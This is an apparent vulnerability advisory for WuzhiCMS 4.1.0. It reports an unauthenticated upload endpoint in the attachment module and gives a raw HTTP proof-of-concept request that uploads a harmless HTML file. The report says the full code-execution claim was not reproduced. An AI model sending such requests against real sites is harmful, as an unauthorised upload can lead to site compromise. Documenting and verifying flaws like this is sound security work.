# WuzhiCMS 4.1.0 — Unauthorized Upload Entry (VULN-007, partial)

| Field | Value |
|-------|-------|
| **Vendor** | WuzhiCMS |
| **Product** | WuzhiCMS |
| **Version** | 4.1.0 |
| **Type** | Unrestricted Upload (CWE-434) |
| **Authentication** | None (upload endpoint reachable) |

## Summary

The attachment module exposes an upload endpoint without authentication. Code path exists for HTML/file upload; exploitability depends on server configuration (GD extension, upload path execution).

## Proof of Concept

```http
POST /index.php?m=attachment&f=index&v=upload&action=uploadfile HTTP/1.1
Host: TARGET
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW
Connection: close

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="upfile"; filename="poc.html"
Content-Type: text/html

<html><body>PoC</body></html>
------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

## Note

- **Grey zone / partial:** Test environment returned upload JSON but uploaded HTML returned 404; GIF failed due to missing GD extension.
- **§14 full RCE claim not reproduced** in default Docker deployment — treat as environment-dependent.

## References

- PoC verification report §14 / ⚠️ partial section
